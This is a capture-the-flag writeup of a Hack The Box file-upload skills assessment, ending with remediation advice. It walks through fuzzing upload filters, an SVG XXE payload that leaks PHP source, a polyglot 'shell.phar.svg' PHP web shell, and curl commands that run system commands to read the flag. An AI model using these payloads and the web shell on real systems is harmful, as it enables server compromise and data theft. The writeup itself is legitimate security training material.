# File Upload Attacks — Skills Assessment (HTB) — Writeup

> **Type:** HTB Skill Assessment
> **Category:** Web
> **Difficulty:** Medium
> **Date:** [2026-07-14]

---

## TL;DR

A contact form's image upload endpoint enforced extension blacklisting, extension whitelisting, Content-Type/MIME validation, and file size limits — but the whitelist regex and content-type checks both accepted `svg`-style values. This allowed an SVG file with an XXE payload to disclose the PHP source of the upload handler, which revealed the exact validation logic and upload path. Using that, a combined `.phar.svg` file embedding both an XXE entity and a raw PHP command-execution snippet was uploaded and executed directly via the webserver, giving arbitrary command execution and access to the root-level flag file.

---

## Table of Contents
- [Summary](#summary)
- [Objective / Target Info](#Objective--target-info)
- [Reconnaissance](#reconnaissance)
- [Enumeration](#enumeration)
- [Vulnerability Details](#vulnerability-details)
- [Exploitation / Proof of Concept](#exploitation--proof-of-concept)
- [Impact](#impact)
- [Remediation](#remediation)
- [Flags / Root Cause](#flags--root-cause)
- [Lessons Learned](#lessons-learned)
- [References](#references)

---

## Summary

The target was a website with a "Contact Us" section featuring an image upload form. The goal was to exploit the upload functionality to achieve code execution and read the flag located at the filesystem root (`/`). The form employed four layers of validation (extension blacklist, extension whitelist, Content-Type/MIME check, file size cap), all of which were bypassed by chaining an extension-fuzzing discovery step, a Content-Type fuzzing step, an XXE-based source disclosure step, and finally a crafted polyglot upload that executed as PHP.

## Objective / Target Info

**Objective:** Exploit upload form to read the flag found at root directory "/"

**Target:** Contact form with image upload functionality that employs multiple security layers: 
- Extension validation (blacklist + whitelist)
- Content-Type Validation 
- MIME-Type validation 
- File size restrictions


## Reconnaissance

**Discovery process:**
- Navigated to the website root page and located the "Contact Us" section, which contained an image upload widget.
- Observed that uploaded images rendered immediately after selecting the upload icon — no explicit "Submit" click was required.
- Noted that the uploaded file's storage path was not directly visible in the UI (image displayed via a base64-encoded string), suggesting the actual server-side path needed to be discovered separately.

**Key observations:**
```
✅ Image uploads work immediately
🔒 Upload directory path hidden (base64 encoding in response)
🎯 Direct file execution likely possible given PHP backend
```

## Enumeration

### Burp Suite setup

Intercepted the upload request in Burp Suite (proxy set via FoxyProxy, `Ctrl+I` to send to Intruder):

```http
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=--boundary

----boundary
Content-Disposition: form-data; name="uploadFile"; filename="test§.jpg§"
Content-Type: image/jpeg

[file content]
----boundary--
```

### Extension bypass fuzzing

Fuzzed the filename extension using a PHP-relevant extensions wordlist:

```bash
wget https://github.com/danielmiessler/SecLists/raw/master/Discovery/Web-Content/web-extensions.txt
```

**Method:**
1. Cleared default Intruder payload markers.
2. Set payload marker around the extension: `§.jpg§`.
3. Disabled "URL-encode these characters".
4. Loaded the extensions wordlist and ran the attack.

**Discovered allowed extensions** (responses returned "Only images are allowed" rather than "Extension not allowed", indicating they passed the blacklist but were still caught by the whitelist):

```
✅ .pht
✅ .phtm
✅ .phar
✅ .pgif
```

### Content-Type bypass fuzzing

Fuzzed the `Content-Type` header value using an image-filtered content-type wordlist:

```bash
wget https://github.com/danielmiessler/SecLists/raw/master/Discovery/Web-Content/web-all-content-types.txt
cat web-all-content-types.txt | grep 'image/' >> image-contents-type.txt
```

Payload position:
```http
Content-Type: §image/jpeg§
```

**Results:**
```
✅ image/jpg     - Upload successful
✅ image/jpeg    - Upload successful
✅ image/png     - Upload successful
✅ image/svg+xml - Upload successful ⭐ (key finding)
❌ Others        - "Only images are allowed"
```

The acceptance of `image/svg+xml` was the pivot point — SVG is an XML-based format, opening the door to XXE.

## Vulnerability Details

- **Vulnerability class:** Unrestricted file upload leading to Remote Code Execution, via XXE-assisted source disclosure and validation-logic bypass (CWE-434: Unrestricted Upload of File with Dangerous Type; CWE-611: Improper Restriction of XML External Entity Reference).
- **Location:** `/upload.php` upload handler.
- **Root cause:** The server validated uploads using regexes that were broader than intended:
  - Blacklist only matched `.ph(p|ps|tml)$` exactly, missing variants like `.phar`, `.pht`, `.pgif`.
  - Whitelist regex `^.+\.[a-z]{2,3}g$` was intended to allow standard image extensions (jpg, png, gif) but also matched `.phar` and `.svg`.
  - Content-Type/MIME check regex `image\/[a-z]{2,3}g` matched legitimate image types **and** `image/svg+xml`.
  - SVG files are XML documents interpreted by the browser/server tooling, and PHP will still execute embedded `<?php ?>` tags if the file is served through the PHP interpreter (or read via `php://filter` wrappers), enabling both source disclosure and code execution through the same upload primitive.

### Disclosed source (`upload.php`, retrieved via XXE — see below)

```php
<?php
require_once('./common-functions.php');

// uploaded files directory
$target_dir = "./user_feedback_submissions/";

// rename before storing
$fileName = date('ymd') . '_' . basename($_FILES["uploadFile"]["name"]);
$target_file = $target_dir . $fileName;

// get content headers
$contentType = $_FILES['uploadFile']['type'];
$MIMEtype = mime_content_type($_FILES['uploadFile']['tmp_name']);

// blacklist test
if (preg_match('/.+\.ph(p|ps|tml)/', $fileName)) {
    echo "Extension not allowed";
    die();
}

// whitelist test
if (!preg_match('/^.+\.[a-z]{2,3}g$/', $fileName)) {
    echo "Only images are allowed";
    die();
}

// type test
foreach (array($contentType, $MIMEtype) as $type) {
    if (!preg_match('/image\/[a-z]{2,3}g/', $type)) {
        echo "Only images are allowed";
        die();
    }
}

// size test
if ($_FILES["uploadFile"]["size"] > 500000) {
    echo "File too large";
    die();
}

if (move_uploaded_file($_FILES["uploadFile"]["tmp_name"], $target_file)) {
    displayHTMLImage($target_file);
} else {
    echo "File failed to upload";
}
```

**Intelligence gathered from source:**
- Upload directory: `./user_feedback_submissions/`
- Filename pattern: `date('ymd') . '_' . basename(original_filename)` — meaning the stored filename is predictable if the upload date is known.
- All four validation layers confirmed, along with the exact regexes to bypass.

## Exploitation / Proof of Concept

### Step 1 — XXE payload to disclose source code

```bash
cat << 'EOF' > shell.svg
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php"> ]>
<svg>&xxe;</svg>
EOF
```

Renamed for any client-side filename checks, then uploaded via Burp with the filename and Content-Type overridden back to `.svg` / `image/svg+xml`:

```http
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=--boundary

----boundary
Content-Disposition: form-data; name="uploadFile"; filename="shell.svg"
Content-Type: image/svg+xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php"> ]>
<svg>&xxe;</svg>
----boundary--
```

Decoded the returned base64 blob to recover `upload.php`'s source (shown above):

```bash
echo '[base64 blob from response]' | base64 -d
```

### Step 2 — Combined XXE + PHP polyglot upload

With the validation logic known, crafted a single file that:
- Ends in `.svg` → satisfies the whitelist regex (`[a-z]{2,3}g$`).
- Is sent with `Content-Type: image/svg+xml` → satisfies the type-check regex.
- Contains `.phar` in the middle of the filename (not at the end) → does not match the blacklist regex, which only anchors on the trailing extension.
- Embeds a raw PHP command-execution snippet inside the SVG body.

```bash
cat << 'EOF' > shell.phar.svg
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php"> ]>
<svg>&xxe;</svg>
<?php system($_REQUEST['cmd']); ?>
EOF
```

Uploaded via Burp:

```http
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=--boundary

----boundary
Content-Disposition: form-data; name="uploadFile"; filename="shell.phar.svg"
Content-Type: image/svg+xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php"> ]>
<svg>&xxe;</svg>
<?php system($_REQUEST['cmd']); ?>
----boundary--
```

### Step 3 — Locate and execute the shell

Since the stored filename is `date('ymd') . '_' . original_filename`, the path was computed using the upload date:

```bash
YMD=$(date +%y%m%d)
echo "Shell location: /contact/user_feedback_submissions/${YMD}_shell.phar.svg"
```

Verified command execution:

```bash
curl "http://TARGET_IP:PORT/contact/user_feedback_submissions/${YMD}_shell.phar.svg?cmd=ls+/"
```

```
bin
boot
dev
etc
flag_2b8f1d2da162d8c44b3696a1dd8a91c9.txt
home
...
```

Retrieved the flag:

```bash
curl "http://TARGET_IP:PORT/contact/user_feedback_submissions/${YMD}_shell.phar.svg?cmd=cat+/flag_2b8f1d2da162d8c44b3696a1dd8a91c9.txt"
```

## Flags / Root Cause

- **Flag:** `HTB{...}`
- **Core takeaway:** Overly permissive regex-based validation (whitelist and content-type) combined with predictable storage paths allowed an SVG/XXE polyglot to both leak the validation source code and subsequently bypass it entirely, turning an "image upload" feature into unauthenticated RCE.

## Impact

An unauthenticated user with access to the contact form's upload feature can achieve arbitrary command execution on the underlying server. This translates to full compromise of the web application host: reading any file on the filesystem (as demonstrated), modifying/deleting data, pivoting to internal network resources, and establishing persistence. Because the upload path and filename are predictable (date-based), an attacker does not need directory listing or additional information disclosure beyond the source code leak to locate their planted shell.

## Remediation

- Validate file type using a strict allow-list on the file's actual content (magic bytes / server-side image re-encoding), not just filename extension or client-supplied Content-Type/MIME strings.
- Never trust the `Content-Type` header or `mime_content_type()` output alone — both can be influenced or coincide with the accepted regex; verify actual image structure (e.g., re-render uploads with an image library, stripping any embedded scripts/XML).
- Disable external entity resolution in any XML/SVG parser (`libxml_disable_entity_loader(true)` and equivalent) to prevent XXE regardless of upload validation outcome.
- Store uploads outside the webroot, or serve them from a location where the webserver will never interpret them as executable (no PHP handler mapped to the upload directory).
- Avoid predictable filenames; use random, non-guessable names for stored uploads.
- Tighten the blacklist/whitelist regexes to anchor precisely on a fixed set of extensions (e.g., `\.(jpe?g|png|gif)$` case-insensitively) rather than permissive character classes like `[a-z]{2,3}g$`.



## Lessons Learned

- Regex-based file validation is fragile; always test the actual regex logic against edge-case extensions (`.phar`, `.pht`, `.pgif`) rather than assuming a blacklist covers all PHP-executable variants.
- SVG uploads are a recurring high-risk vector because they are simultaneously "images" and full XML documents — treat `image/svg+xml` as a red flag in any upload allow-list.
- When source code can be leaked (via XXE, LFI, etc.), always pull the validating code itself before continuing to fuzz blindly — it converts guesswork into a precise bypass.
- Predictable filename schemes (date-based, sequential IDs) turn a "hidden" upload directory into a solvable path even without directory listing.

## References

- [PortSwigger — XXE (XML External Entity) injection](https://portswigger.net/web-security/xxe)
- [PayloadsAllTheThings — Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
- [SecLists — web-extensions.txt](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-extensions.txt)
- [SecLists — web-all-content-types.txt](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-all-content-types.txt)
